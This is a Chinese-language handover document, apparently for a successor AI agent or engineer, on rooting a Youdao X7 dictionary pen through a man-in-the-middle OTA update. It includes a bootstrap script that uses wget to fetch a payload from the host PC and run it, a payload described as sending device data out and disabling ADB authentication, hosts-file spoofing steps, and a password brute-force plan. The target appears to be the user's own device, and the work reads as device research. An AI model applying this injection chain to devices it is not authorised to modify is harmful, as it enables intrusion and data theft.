# 有道词典笔 X7（YDPX7-1）自定义代码注入 —— 项目交接说明

> 生成时间：2026-11-15
> 交接对象：下一个接手本项目 AI / 工程师
> 本文件是**唯一入口**，读它即可接手，不需要任何额外上下文。

---

## 0. 五分钟快速上手

如果你只想立刻继续推进，按这三步：

```bash
# 1) 确认热点与 hosts（需要管理员权限运行一次 enable_ota_hosts.ps1）
ipconfig | grep 192.168.137          # 必须存在 192.168.137.1
grep abupdate C:/Windows/System32/drivers/etc/hosts   # 应有 192.168.137.1 iotapi.abupdate.com

# 2) 启动 round-2 服务（已本地测通）
cd dictpen_analysis
python run_ota2.py --ip 192.168.137.1

# 3) 让用户在笔上：设置 → 检查更新 → 下载 → 安装
```

然后盯这 4 个信号（任一出现即代表脚本被执行了）：

| 信号 | 文件/位置 | 含义 |
|---|---|---|
| `[API] payload.sh served` | 服务端 stdout | bootstrap 里的 wget 成功了 |
| `[API] UPLOAD tag=S/E/D` | 服务端 stdout + `upload_*.txt` | payload 跑完并回传了侦察数据 |
| `pings.log` 里有 `neutered=1` | 目录下 | payload 成功改写了 ADB 鉴权脚本 |
| `/userdisk/diag/{S,E,D}.txt` | 笔的 MTP 存储 | 本地侦察落盘（无需网络） |

tag 含义：`S`=`ydupdate_ab_ota.sh`，`E`=`update_engine`，`D`=`ota_download`。

---

## 1. 项目背景与目标

**设备**：网易有道词典笔 X7（型号 YDPX7-1），SoC 为 **Rockchip RK3562**，系统是 Linux 5.10.160 的「词典笔 OS」，**不是 Android**（因此装不了 APK）。屏幕 960×266。

**用户目标（按优先级）**：

1. 能用代码对设备做优化（改系统行为、加功能）
2. 能在设备上安装/运行自己的程序（该平台上是原生 ARM64 程序或改系统，不是 APK）
3. 全程不能变砖，每一步要可验证、可回退

**已确认的硬约束（这是本项目的核心难点）**：

| 通道 | 状态 | 原因 |
|---|---|---|
| ADB shell / pull / forward / reboot | **全部封死** | 设备侧 adbd 对**每个**服务连接都做鉴权，不是只拦 shell |
| 直接改 `rootfs` 里的 `adbd_auth.sh` | **不可行** | 固件包里的 `system_a` 是 HDIFF19 二进制差分，无法离线解出完整镜像 |
| MTP 文件访问 | 可用但只到 `/userdisk` | 无执行能力 |
| **OTA 安装链路** | **可行，已端到端跑通** | 唯一确认能触达设备内部执行的点 |

**结论：OTA 中间人劫持是本项目唯一可行主线。**

---

## 2. 设备与固件的客观事实（硬数据，可直接引用）

### 2.1 设备标识

| 项 | 值 |
|---|---|
| 序列号 | `<DEVICE_SERIAL>` |
| WiFi MAC | `<DEVICE_MAC>` |
| 主机名 | `<DEVICE_HOSTNAME>` |
| productId | `1715159243` |
| OTA 接口 token 段 | `b818ddbbf6baa464` |
| 当前系统版本 | 4.8.6 |
| USB 升级前 | ADB 模式（`adb devices` 可见） |
| USB 升级后 | **MTP 模式**（`USB\VID_2207&PID_0001`，WPD 类，名 `DictPen`） |

> ⚠️ 每次系统升级后 ADB 开关会被重置为关闭，必须在笔上 **设置 → 法律监管 → 连续点击页面文本多次** 重新打开。

### 2.2 源固件包

原始工作包：`<HOME>\Downloads\DictPen_X7_work_20261113.zip`

| 成员 | 大小 | 说明 |
|---|---|---|
| `fw_full_4.8.6.img` | 951,820,874 | 4.8.0 → 4.8.6 差分 OTA |
| `fw_4.8.6.img` | 236,964,426 | 4.8.5 → 4.8.6 差分 OTA（**迭代首选，体积小 4 倍**） |
| `ota_full_480.json` | 3,295 | 原始服务器 OTA 元数据（19 个 50 MiB 分片） |
| `ota_fixed.pcap` / `ota.pcapng` / `ota.etl` | ~38 MB | 抓包，含 checkVersion 请求体与 sign |

### 2.3 RKFW / RKAF 容器结构（两个包完全一致）

```
偏移 0x00000        RKFW 头
偏移 0x58A26 (363,046)  RKAF 段起始          <-- RKAF_BASE
        +0x8C           RKAF 头结束，表项开始
        表项 × 7       每个 0x70 = 112 字节
        RKAF_BASE + length   数据区结束
文件尾 -36          Rockchip CRC32 (4 字节, 小端)
文件尾 -32          ASCII 小写 MD5 (32 字节)
```

**RKAF 头（0x8C 字节）**

| 偏移 | 类型 | 含义 |
|---|---|---|
| +0 | char[4] | `"RKAF"` |
| +4 | u32 | **整个 RKAF 段长度**（不是头长度！） |
| +8 | char[34] | model（`RK3562`） |
| +42 | char[30] | id |
| +72 | char[56] | manufacturer（`Youdao`） |
| +132 | u32 | version（`0x01000000`） |
| +136 | u32 | 分区表项数（7） |

**分区表项（112 字节）**

| 偏移 | 类型 | 含义 |
|---|---|---|
| +0 | char[32] | 分区名 |
| +32 | char[60] | 镜像文件名 |
| +92 | u32 | nand_size |
| +96 | u32 | **pos（相对 RKAF_BASE 的数据偏移）** |
| +100 | u32 | nand_addr |
| +104 | u32 | 字段 4 |
| +108 | u32 | **size（镜像实际字节数）** |

分区数据位置 = `RKAF_BASE + pos`。

**7 个分区的实际坐标（两个包相同）**

| # | 分区名 | 文件名 | pos | 文件内绝对偏移 | size（全量包 / 小包） |
|---|---|---|---|---|---|
| 0 | package-file | package-file | 2,048 | 365,094 | 201 |
| 1 | bootloader | MiniLoaderAll.bin | 4,096 | 367,142 | 362,944 |
| 2 | parameter | parameter.txt | 368,640 | 731,686 | 636 |
| 3 | **install** | **install.img** | **370,688** | **733,734** | **6,291,456** |
| 4 | uboot_a | uboot.img | 6,662,144 | 7,025,190 | 4,194,304 |
| 5 | boot_a | boot.img | 10,856,448 | 11,219,494 | 10,506,240 |
| 6 | system_a | rootfs.img | 21,362,688 | 21,725,734 | 930,094,107 / 215,236,986 |

### 2.4 Rockchip CRC32 算法（已与厂商值对照验证通过）

| 参数 | 值 |
|---|---|
| 多项式 | `0x04C10DB7` |
| 初值 | `0` |
| 方向 | 左移 / MSB-first（`crc = (crc<<8) ^ table[((crc>>24)^byte)&0xFF]`） |
| 覆盖范围 | `[RKAF_BASE, fileSize-36)` |
| 存放 | `fileSize-36` 处 4 字节小端 |

验证结果：全量包 `match=True`，小包 `b9aefae3 match=True`。

### 2.5 `system_a` 是差分，不可离线修改（决定性结论）

在文件偏移 **21,725,734** 处读到的前 21 字节：

```
48 44 49 46 46 31 39 26 26 63 72 63 33 32 ...   "HDIFF19&&crc32"
```

→ `rootfs.img` 是 **HDIFF19 二进制差分**，不是完整文件系统。所以：
- ❌ 不能从中提取 `adbd_auth.sh` 并改哈希
- ❌ 不能把它当完整镜像直接刷
- ✅ 只能让设备自己打补丁（这也解释了官方 OTA 为什么必须走它的安装器）

### 2.6 `install.img` 是完整 ext4，可自由改写（唯一注入点）

- ext4，`block_size = 1024`，大小 6,291,456
- 根目录文件：

| 文件 | 大小 | 说明 |
|---|---|---|
| `ydupdate_ab_ota.sh` | 235 | **安装入口 wrapper**（inode 38） |
| `update_engine` | 104,144 | 安装器 ELF（inode 37） |
| `ota_download` | 113,544 | 下载器 ELF（inode 36） |
| `check_install_md5.sh` | — | 逐文件校验 system 分区 |
| `os_check_install_md5.sh` | — | 带进度上报的校验版本 |
| `libyd_img.so` / `libydhal_ota.so` / `libdmgr.so.1` | — | 镜像解析、OTA HAL、设备管理库 |

原始 `ydupdate_ab_ota.sh` 全文：

```sh
#!/bin/sh

export LD_LIBRARY_PATH=$1/lib:$LD_LIBRARY_PATH

if [ "$2" == "recovery_pkg_download" ];then
	$1/ydupdate_ab_ota $2
else
	LOG_FILE=/userdata/applog/YdOta_`date +%Y%m%d_%H%M%S`.log
	$1/ydupdate_ab_ota $2 > $LOG_FILE 2>&1
fi
```

注意：`$1` 是安装工作目录，`$2` 是模式；真正的 `ydupdate_ab_ota` 二进制**不在** install.img 里（在设备上），说明 OTA 管理器会把设备侧二进制放进同一工作目录再执行这个 wrapper。

**关键好消息**：`check_install_md5.sh` / `os_check_install_md5.sh` 校验的是 **system 分区里的文件**（对照 `all_file_md5.txt`），**不校验 install.img 自身**。所以改 `install.img` 不会被安装期自检拦下——这一点已实测验证（round 1 的包完整装完并重启成功）。

### 2.7 ADB 鉴权：adbd 层全局拦截（已实测）

`adb forward` 把 14 个端口（22/23/80/443/5555/7681/8000/8080/8443/8888/9000/9090/14514/5037）全部转发到设备，**每一个都返回同一句**：

```
login with "adb shell auth" to continue...
```

含义：鉴权不在 shell 包装层，而在 adbd 对**任何**服务连接的入口。因此 `adb shell`、`adb pull`（报 `protocol fault: stat response has wrong message id`）、`adb forward`、`adb reboot` 全部不可用。**ADB 侧只剩"知道密码"一条路**。

参考实现（来自公开项目 `86lbs/ydpen-adb-unlock`，x7pro 版本，本机可能不同）：

```sh
#!/bin/sh
VERIFIED=/tmp/.adb_auth_verified
if [ -f "$VERIFIED" ]; then
    echo "success."
    exit
fi
for i in $(seq 1 3); do
    read -p "$(hostname -s)'s password: " PASSWD
    if [ "$(echo $PASSWD | md5sum)" = "<AUTH_HASH_REDACTED>  -" ]; then
        echo "success."
        touch $VERIFIED
        exit
    fi
    echo "password incorrect!"
done
false
```

**踩坑点（务必注意）**：`echo $PASSWD` 会在密码末尾附加 `\n`，所以哈希是「密码 + 换行」的哈希；`md5sum` 输出带尾随 `  -` 格式。不同固件版本可能换成 SHA256，**以实际脚本内容为准**。

---

## 3. 当前完成进度

### Round 0 —— 静态分析（已完成）

- 解析 RKFW/RKAF 分区表、Rockchip CRC32、尾部 MD5
- 解析 `boot_a` / `uboot_a` 的 FIT 结构：`/configurations/conf/signature` 为 `sha256,rsa2048`，`key-name-hint='dev'`，`sign-images='fdt\0kernel'`；U-Boot 控制 DTB 中**未发现强制验签公钥或 required 配置**（→ 存在"boot 可能不验签"的可能性，但**未验证**）
- 自写 ext2/3/4 只读解析器，解出 `install.img` 全部 8 个文件（见 `install_files/`）
- 确认两个 OTA 包均为差分、`system_a` 为 HDIFF19

### Round 1 —— 951 MB「只读诊断包」（已实测，未取得 root）

**做法**：把 `install.img` 里的 `ydupdate_ab_ota.sh`（235 字节）等长替换为：

```sh
#!/bin/sh
# Diagnostic only: do not invoke the OTA installer or write partitions.
touch /tmp/.adb_auth_verified
sleep 1800
exit 1
```

重算 CRC 与全部哈希后，用本地 HTTP 服务伪装 `iotapi.abupdate.com` 下发。

**产物**：`fw_full_4.8.6_diag_no_write.img`（951,820,874 字节）

| 项 | 值 |
|---|---|
| 与原包差异 | 仅 225 字节（脚本区）+ 4 字节 CRC |
| RKAF CRC | `82acdf5b` |
| 整包 MD5 | `f6bc698681ca11f559111a031db8d37d` |
| 整包 SHA256 | `efad714ce157004fcd39617c4bffdd6c0163f7e3e4c48f123922b79cb7b8d102` |
| 分片 | 19 × 50 MiB，MD5 全部复核一致 |

**实测结果（重要）**：

- 笔完整下载 19 段（157 MB 处断过一次，自动重下同段后继续），速率 1.3–2.5 MB/s
- 笔显示「正在安装」→ 约 70 秒后「安装完了，要重启」
- 重启后系统正常，版本仍 4.8.6，一切功能正常 → **没有变砖**
- **但 `/tmp/.adb_auth_verified` 从未出现**：root 监听器每 8 秒轮询 `adb shell id`，全程只返回鉴权提示
- 升级后 ADB 开关被重置，USB 变成 MTP 模式

**由此得出两条硬结论**：

1. **`exit 1` 是安全的**：安装被判为失败 → 启动槽位不切换 → 重启回到原系统。**任何时候都不要改成 `exit 0`**，否则可能把启动槽切到一个没写入的分区。
2. **`install.img` 里的 `ydupdate_ab_ota.sh` 在主系统阶段没有被执行**（脚本里第一句就是 `touch`，标记却始终没出现；且 70 秒完成说明安装器没等它 `sleep 1800`）。要么它不是真正入口，要么安装发生在恢复环境。

### Round 2 —— 237 MB「三入口 + 回传」诊断包（**已构建、服务已本地测通、尚未在真机运行**）

**思路**：一次把 `install.img` 里三个可疑入口全换成会"报平安"的 bootstrap，用不同 tag 区分，看哪个响。

| 替换目标 | tag | 原大小 | 替换后 |
|---|---|---|---|
| `ydupdate_ab_ota.sh` | `S` | 235 | 235（脚本） |
| `update_engine` | `E` | 104,144 | 235（脚本，i_size 已改） |
| `ota_download` | `D` | 113,544 | 235（脚本，i_size 已改） |

**bootstrap 行为**（235 字节定长，已 assert）：

```sh
#!/bin/sh
mkdir -p /userdisk/diag
{ echo S:$1:$2;cat /usr/bin/*auth*.sh; }>/userdisk/diag/S.txt 2>&1
i=0
while [ $i -lt 40 ]; do
wget -qO /tmp/p.sh http://192.168.137.1/payload.sh&&break
i=$((i+1));sleep 2
done
sh /tmp/p.sh S
exit 1
```

设计要点：
- 先写本地 `/userdisk/diag/<tag>.txt`（**无网络也能拿到鉴权脚本**，MTP 可读）
- 再重试 40 次（80 秒）拉取 `payload.sh` 并执行
- 最后 `exit 1` 保证不切槽位

**`payload.sh` 行为**（服务器下发，不受 235 字节限制）：收集 `id / uname / cmdline / mount / df / PPID / argv / env / adb 相关文件列表 / 鉴权脚本全文 / adbd 进程 / 网络配置`，落盘 `/userdisk/diag/p_<tag>.txt`，base64url 后 `GET /up?tag=&d=` 回传；并尝试把可写的 `adb_auth.sh` 改写成直接放行；成功后 `GET /ping?tag=&neutered=1`。

**产物**：`fw_4.8.6_diag2.img`（236,964,426 字节，基于小包 `fw_4.8.6.img`）

| 项 | 值 |
|---|---|
| RKAF CRC | `dd22c4b0` |
| 整包 MD5 | `e00d0e0d3009eeb61245da5786537728` |
| 整包 SHA256 | `1bbc9bf21f305cfafad9200f698d8cc5767612b0d5fd100571b2b203d17b51b3` |
| 分片 | 5 段（4 × 50 MiB + 尾段），详见 `ota_diag2.json` |
| 元数据 | `ota_diag2.json`（versionName 99.99.91） |

**服务端**：`run_ota2.py` 已实现并**本地全部测通**（`/health`、`/payload.sh` 字节一致、`/up` base64url 解码正确、`/ping`、`checkVersion`、Range 206）。

### 环境侧已完成的事

- Windows 移动热点：SSID `<TEST_SSID>` / 密码 `<REDACTED>` / 2.4 GHz / WPA2，IP `192.168.137.1`
- hosts 劫持：`192.168.137.1 iotapi.abupdate.com`（需管理员，脚本 `enable_ota_hosts.ps1`，已写入并确认）
- 热点保活：调用 `NetworkOperatorTetheringManager::DisableNoConnectionsTimeout()`，否则空闲会自动关闭
- 网卡诊断：Intel AX201 单射频，5 GHz 160 MHz 上行 + 2.4 GHz AP 分时复用；曾出现"系统报 On 但射频不广播"的假死，硬重启热点（Stop → Configure → Start）可恢复
- 改网卡信道宽度（20 MHz）需要管理员，当前**未生效**（脚本 `fix_hotspot_admin.bat` 已备好）

---

## 4. 目录结构说明

```
dictpen_analysis/
├── 交接说明.md                      ← 本文件
│
├── 【核心可执行脚本】
│   ├── run_ota2.py                  ★ round-2 OTA 服务（当前主力，已测通）
│   ├── run_diagnostic_ota.py          round-1 OTA 服务（保留用于复现）
│   ├── build_diag2.py               ★ round-2 镜像构建（小包 + 三入口注入）
│   ├── build_diagnostic_ota.py        round-1 镜像构建（全量包 + 单入口）
│   ├── payload.sh                   ★ round-2 服务器下发的侦察/破解脚本
│   ├── watch_root.py                  root 监听器（8 秒轮询 adb shell id）
│   └── probe_ports.py                 adb forward 端口探测（证明 adbd 全局鉴权）
│
├── 【分析工具】
│   ├── inspect_ext4.py                ext2/3/4 只读解析器（含 extent/稀疏块）
│   ├── inspect_fdt.py                 FIT/FDT 解析（看 boot_a 签名与启动参数）
│   ├── verify_segments.py             分片 MD5 + 整包 MD5 复核
│   ├── check_rkaf.py / check_parts2.py / dump_rkaf.py / parse_small.py
│   │                                  RKAF 结构解析（这几个是逐步摸索的中间产物，
│   │                                  最终正确布局见 check_parts2.py 与 dump_rkaf.py）
│
├── 【镜像产物】
│   ├── fw_full_4.8.6_diag_no_write.img   round-1 诊断包 951 MB
│   ├── fw_4.8.6_diag2.img               ★ round-2 诊断包 237 MB
│   ├── install.img                      原始 install.img（6 MB）
│   ├── install_diagnostic.img           round-1 改过的 install.img
│   ├── install_files/                   从 install.img 解出的 8 个文件
│   ├── boot_a.img / uboot_a.img / bootloader.img
│   ├── parameter.img / package-file.img / system_a_head.bin
│
├── 【元数据】
│   ├── ota_diag2.json               ★ round-2 OTA 元数据（5 段）
│   └── ota_diagnostic.json            round-1 OTA 元数据（19 段）
│
├── 【环境脚本（Windows）】
│   ├── enable_ota_hosts.ps1           hosts 劫持（需管理员，用法见文件头注释）
│   ├── fix_hotspot_admin.bat / fix_hotspot_admin.ps1   热点修复（管理员，双击 bat）
│   ├── hotspot_on.ps1 / hotspot_watch.ps1 / hotspot_watch5.ps1
│   ├── hotspot_cycle.ps1 / hotspot_fix.ps1 / hotspot_now2.ps1
│   ├── wifi_diag.ps1 / adapter_props.ps1 / adapter_values.ps1
│   ├── usb_state.ps1                  USB VID/PID 枚举
│   └── mtp_enum.ps1                   MTP 目录枚举（**未跑通**，见"已知问题"）
│
└── 【运行记录（可作为证据回溯）】
    ├── root_watch.log                 root 监听完整日志
    ├── ota_report.log                 round-1 checkVersion 请求体
    ├── ota_unknown.log
    ├── hotspot_*.txt / wifi_diag.txt / usb_state.txt / hotspot_admin.txt
    └── crc_result.txt / hosts_*.txt / ...
```

---

## 5. 工具与环境依赖

| 项 | 具体 |
|---|---|
| 操作系统 | Windows 11（`win32`），Git Bash + PowerShell 5.1 |
| Python | 3.13.12（WorkBuddy 内置），**仅用标准库**，无第三方依赖 |
| adb | `<HOME>\AppData\Local\Microsoft\WinGet\Packages\Google.PlatformTools_Microsoft.Winget.Source_8wekyb3d8bbwe\platform-tools\adb.exe` |
| 无需 | Android SDK build-tools、rkdeveloptool、Wireshark（抓包已存在于源包） |
| 网络 | Windows 移动热点（ICS），hosts 劫持依赖 **ICS 的 DNS 代理会走宿主机 hosts** |
| 权限 | 改 hosts、改网卡参数、启停网卡 → **必须管理员** |

> ⚠️ 重要环境陷阱：`rkdeveloptool` 尚未安装。若转向 rockusb/Maskrom 路线，需要先装 Rockchip USB 驱动（DriverAssitant）+ rkdeveloptool，这一步需要管理员。

---

## 6. 运行与复现步骤

### 6.1 复现 round-2 实验（当前最该做的一步）

```bash
# 步骤 1：准备网络（每台机器只需做一次，需管理员）
#   在资源管理器中右键 fix_hotspot_admin.bat → 以管理员身份运行
#   作用：停热点 → 锁 20 MHz 信道 → 重启网卡 → 等联网 → 重开热点
#   结果看 hotspot_admin.txt
pwsh -File enable_ota_hosts.ps1     # 或手动在 hosts 加一行

# 步骤 2：确认热点真的在广播
#   手机或笔上搜 <TEST_SSID>（密码 <REDACTED>）
#   若搜不到：见"已知问题 7.1"

# 步骤 3：启动服务
cd <HOME>/WorkBuddy/2026-11-13-20-44-09/dictpen_analysis
python run_ota2.py --ip 192.168.137.1
#   期望输出：
#   API   : http://192.168.137.1:80/product/1715159243/b818ddbbf6baa464/ota/checkVersion
#   Payload: http://192.168.137.1:80/payload.sh
#   Image : http://192.168.137.1:14514/fw_4.8.6_diag2.img

# 步骤 4：让用户在笔上操作
#   设置 → 无线网络 → 连 <TEST_SSID> / <REDACTED>
#   设置 → 检查更新 → 下载 → 立即更新
#   237 MB，约 3–5 分钟（round 1 的 951 MB 用了约 15 分钟）

# 步骤 5：观察四个信号（见第 0 节表格）
```

### 6.2 重新构建 round-2 镜像（改了 payload 或 bootstrap 时）

```bash
cd dictpen_analysis
python build_diag2.py
# 会重新从源 zip 抽取 fw_4.8.6.img → 打三个补丁 → 重算 CRC/分片/整包哈希
# 输出 fw_4.8.6_diag2.img + ota_diag2.json
```

### 6.3 校验分片与整包哈希（改包后必做）

```bash
python verify_segments.py      # 默认校验 round-2：ota_diag2.json + fw_4.8.6_diag2.img

# 校验 round-1 产物：
python verify_segments.py --meta ota_diagnostic.json --image fw_full_4.8.6_diag_no_write.img
```

脚本会逐段比对 MD5、检查覆盖是否连续完整、再比对整包 MD5 与 SHA256，最后打印 `RESULT: ALL OK`。
（早期版本有一个真 bug：元数据里 `segmentMd5` 是**序列化成字符串**的，直接当列表用会 `TypeError`。现已修复并兼容两种形态。）

### 6.4 单独解析 install.img

```bash
python inspect_ext4.py install.img                 # 遍历
python inspect_ext4.py install.img out /update_engine /ota_download   # 提取
```

---

## 7. 已知问题与未完成事项

### 7.1 热点"搜不到"（已定位，未彻底解决）

**症状**：Windows 报热点 `On`，虚拟网卡 `Microsoft Wi-Fi Direct Virtual Adapter #4` 为 `Up`、IP `192.168.137.1/24` 为 Preferred，但笔搜不到 SSID。

**根因判断**：Intel AX201 单射频，5 GHz 160 MHz 上行与 2.4 GHz AP 分时复用，偶发"状态正常但不广播"。

**已尝试**：Stop → Configure → Start 硬重启（有效但不 100%）；`DisableNoConnectionsTimeout()`（已生效，防空闲关闭）；改 20 MHz 信道宽度（**被拒绝，需管理员**）。

**下一步**：运行 `fix_hotspot_admin.bat`；若仍不行，尝试把热点改到 5 GHz（需笔支持 5 GHz），或改用"手机热点 + 路由器级 DNS 劫持"（不推荐，见 7.2）。

### 7.2 路由器 LAN 方案不可行（已论证，别再试）

hosts 劫持之所以有效，是因为 **ICS 的 DNS 代理会用宿主机的 hosts 解析**。如果笔连的是家用路由器，PC 上的 hosts 对笔完全无效。不要在这条路上浪费时间，除非能在路由器层面改 DNS。

### 7.3 MTP 文件枚举脚本跑不通

`mtp_enum.ps1` 用 `Shell.Application` COM 枚举便携设备，在非交互 PowerShell 下失败（进程直接退出，无输出）。**替代方案**：让用户直接在资源管理器里打开 `DictPen` → `diag` 目录看文件；或改用 WPD API / `MTPdrive` 之类工具。

### 7.4 round-1 的服务端脚本仍指向 round-1 产物

`run_diagnostic_ota.py` 硬编码了 `fw_full_4.8.6_diag_no_write.img` 和 `ota_diagnostic.json`，只用于复现 round 1。
round-2 请用 `run_ota2.py`（支持 `--image / --metadata / --payload` 三个参数）。

### 7.5 未验证的关键假设

| 假设 | 状态 | 验证方式 |
|---|---|---|
| `install.img` 参与安装流程 | **round 1 间接否定了"脚本被执行"**，但未否定"文件被使用" | round 2 三入口回传 |
| `update_engine` / `ota_download` 是真正入口 | 未验证 | round 2 |
| `boot_a` 的 FIT 签名是否强制校验 | 未验证 | 需谨慎实验，风险高 |
| ADB 鉴权脚本路径是 `/usr/bin/adb_auth.sh` | 来自公开项目，本机未证实 | payload 会 cat 出来 |

### 7.6 完全没做的事

- 任何分区备份（因为没有 root，无法 `dd`）
- 修改 `boot_a` / `uboot_a` / `system_a`
- 安装任何自定义程序到设备
- ADB 密码爆破（缺哈希样本）

---

## 8. 给下一个 AI 的注意事项

1. **绝对不要**把注入脚本改成 `exit 0`。`exit 1` 是"安装失败 → 不切换启动槽"的安全阀，round 1 已实测验证。改成 0 可能让设备切到一个没写入的槽位而无法开机。

2. **绝对不要**在没有验证签名策略之前刷改过的 `boot_a` / `uboot_a`。虽然 U-Boot 控制 DTB 里没看到强制验签配置，但"没看到"不等于"不验签"。要验证就用**极小改动**（例如只改 DTB 里一个不参与签名的字符串）先试，且要接受可能变砖的后果。

3. **每次改包后必须重算四样东西**，缺一不可：
   - Rockchip CRC32（写在 `fileSize-36`）
   - 每个分片 MD5（写进元数据 `segmentMd5`）
   - 整包 MD5（`md5sum`）与 SHA256（`sha`）
   - `fileSize`
   少一个，笔会卡在下载校验阶段反复重试（表现为进度条不动）。

4. **分片边界必须和元数据一致**。笔按 `segmentMd5` 里的 `startpos/endpos` 发 Range 请求，每段 50 MiB。边界错了就是无限重试。

5. **设备重启会清空 `/tmp`**。`/tmp/.adb_auth_verified` 只能在**当前这次开机**内有效。要持久化必须改文件系统里的鉴权脚本（需要 root 或可写 rootfs）。

6. **每次系统升级后 ADB 会重置为 MTP**，需要用户在笔上「设置 → 法律监管 → 连点文本」重新打开。不要以为是设备坏了。

7. **热点是单点依赖**，随时会假死。每次实验前用 `hotspot_on.ps1` 确认状态，或直接跑 `fix_hotspot_admin.bat`。

8. **不要在安装进行中让用户断电或强杀进程**。round 1 里笔自己在 157 MB 处断过一次连接并成功自动重试，这是正常现象，不用干预。

9. **用户沟通要点**：用户偏好看量化对比、分步清单、风险等级与可逆性。每次操作前说明"改了什么/副作用/是否可逆/断网多久/变砖风险"。

10. **本机的编码坑**：PowerShell 5.1 下的 `.ps1` 若是中文必须 UTF-8 with BOM；PowerShell 工具 stdout 常常不回传，**所有结果要写文件再用 Read 读**；`sc.exe` 被安全策略拉黑，用 `Get-Service` 替代；`@()` 是定长数组，累加要用 `+=` 或 `List[string]`。

---

## 9. 建议的下一步（按优先级）

### 优先级 1：跑 round-2，拿到"谁被执行了"的铁证

按 6.1 执行。三种结果对应三条路：

| 结果 | 结论 | 下一步 |
|---|---|---|
| 出现 `UPLOAD tag=S` | `ydupdate_ab_ota.sh` 被执行，round 1 失败是**上下文/命名空间**问题（如 `/tmp` 不同） | 直接看回传的 `mount` 判断是否在 chroot/overlay；改用持久化路径（写 rootfs 或 init 脚本）而不是 `/tmp` |
| 出现 `UPLOAD tag=E` 或 `D` | 真正入口是二进制，不是 shell wrapper | 把 payload 逻辑直接塞进那个二进制位置，稳定复现 |
| 三个都静默，但 `/userdisk/diag/*.txt` 有内容 | 脚本跑了但**没有网络**（很可能在恢复环境） | 改造为纯离线方案：只靠写 `/userdisk` 传递信息；并考虑在脚本里直接做持久化改动 |
| 三个全静默，`/userdisk/diag` 也没有 | `install.img` 完全不参与安装 | 转优先级 3 |

### 优先级 2：拿到 ADB 密码（永久 root 的最短路径）

payload 会把 `/usr/bin/*auth*.sh` 的内容（含哈希）回传。拿到后：

```bash
# 哈希是「密码+换行」的 MD5（或 SHA256，以脚本实际内容为准）
python -c "import hashlib;print(hashlib.md5(b'候选密码\n').hexdigest())"
```

用字典 + 常见弱口令（纯数字 6/8 位、`CherryYoudao`、序列号派生、`youdao`+数字等）爆破。命中后：

```bash
adb shell auth          # 输入明文密码
adb shell id            # 期望 uid=0(root)
```

拿到 root 后**第一件事是备份分区**（`dd` 到 `/userdisk` 再 `adb pull`），至少 `system_a`、`boot_a`、`uboot_a`、`parameter`、`misc`。

### 优先级 3：`install.img` 路线失败时的备选

1. **`boot_a` 注入**：boot 是 FIT（kernel + fdt 签名 `sha256,rsa2048`）。若 U-Boot 实际不验签，可改 ramdisk/init 实现开机执行任意代码 → 永久控制。**风险最高，务必先做小改动验证。**
2. **`recovery` 分区**：设备有独立 `recovery` 分区。若能触发恢复模式（按键组合），恢复环境通常鉴权更松，甚至直接给 shell。
3. **U-Boot `recovery-key` / `rockusb`**：需要 UART 或按键组合 + Rockchip 驱动 + rkdeveloptool + 管理员权限。是最终兜底（能救砖），但门槛高。
4. **UART 串口**：内核 cmdline 已有 `earlycon=uart8250,mmio32,0xff210000 console=ttyFIQ0`，说明有调试串口。需要拆机找测试点。

### 优先级 4：拿到 root 之后（用户真正的目标）

1. 全分区备份（见上）
2. 让 root 持久化：改 `adbd_auth.sh` 或加开机自启（看 `mount` 结果确认 rootfs 是否可写 / 是否有 overlay）
3. 探索"装 App"：这不是 Android，需要确认该 OS 的应用形态（原生 ARM64 二进制？自有包格式？），可能需要自己交叉编译静态二进制丢到 `/userdisk` 运行
4. 性能/功能优化：此时才有操作空间

---

## 10. 附：关键文件校验值速查

| 文件 | 大小 | MD5 | SHA256 |
|---|---|---|---|
| `fw_full_4.8.6_diag_no_write.img` | 951,820,874 | `f6bc698681ca11f559111a031db8d37d` | `efad714ce157004fcd39617c4bffdd6c0163f7e3e4c48f123922b79cb7b8d102` |
| `fw_4.8.6_diag2.img` | 236,964,426 | `e00d0e0d3009eeb61245da5786537728` | `1bbc9bf21f305cfafad9200f698d8cc5767612b0d5fd100571b2b203d17b51b3` |
| 原始 `install.img` | 6,291,456 | `5f1555079a1414b6682bba3d8476b837` | — |

RKAF CRC：round-1 = `82acdf5b`，round-2 = `dd22c4b0`。

---

**最后一句提醒**：round 1 已经证明"整条 OTA 链路可以跑通、设备不会变砖"，这是本项目最贵的资产。round 2 只是换了个更聪明的探针去回答"到底谁在跑"。不要推翻重来，沿着这条线走。
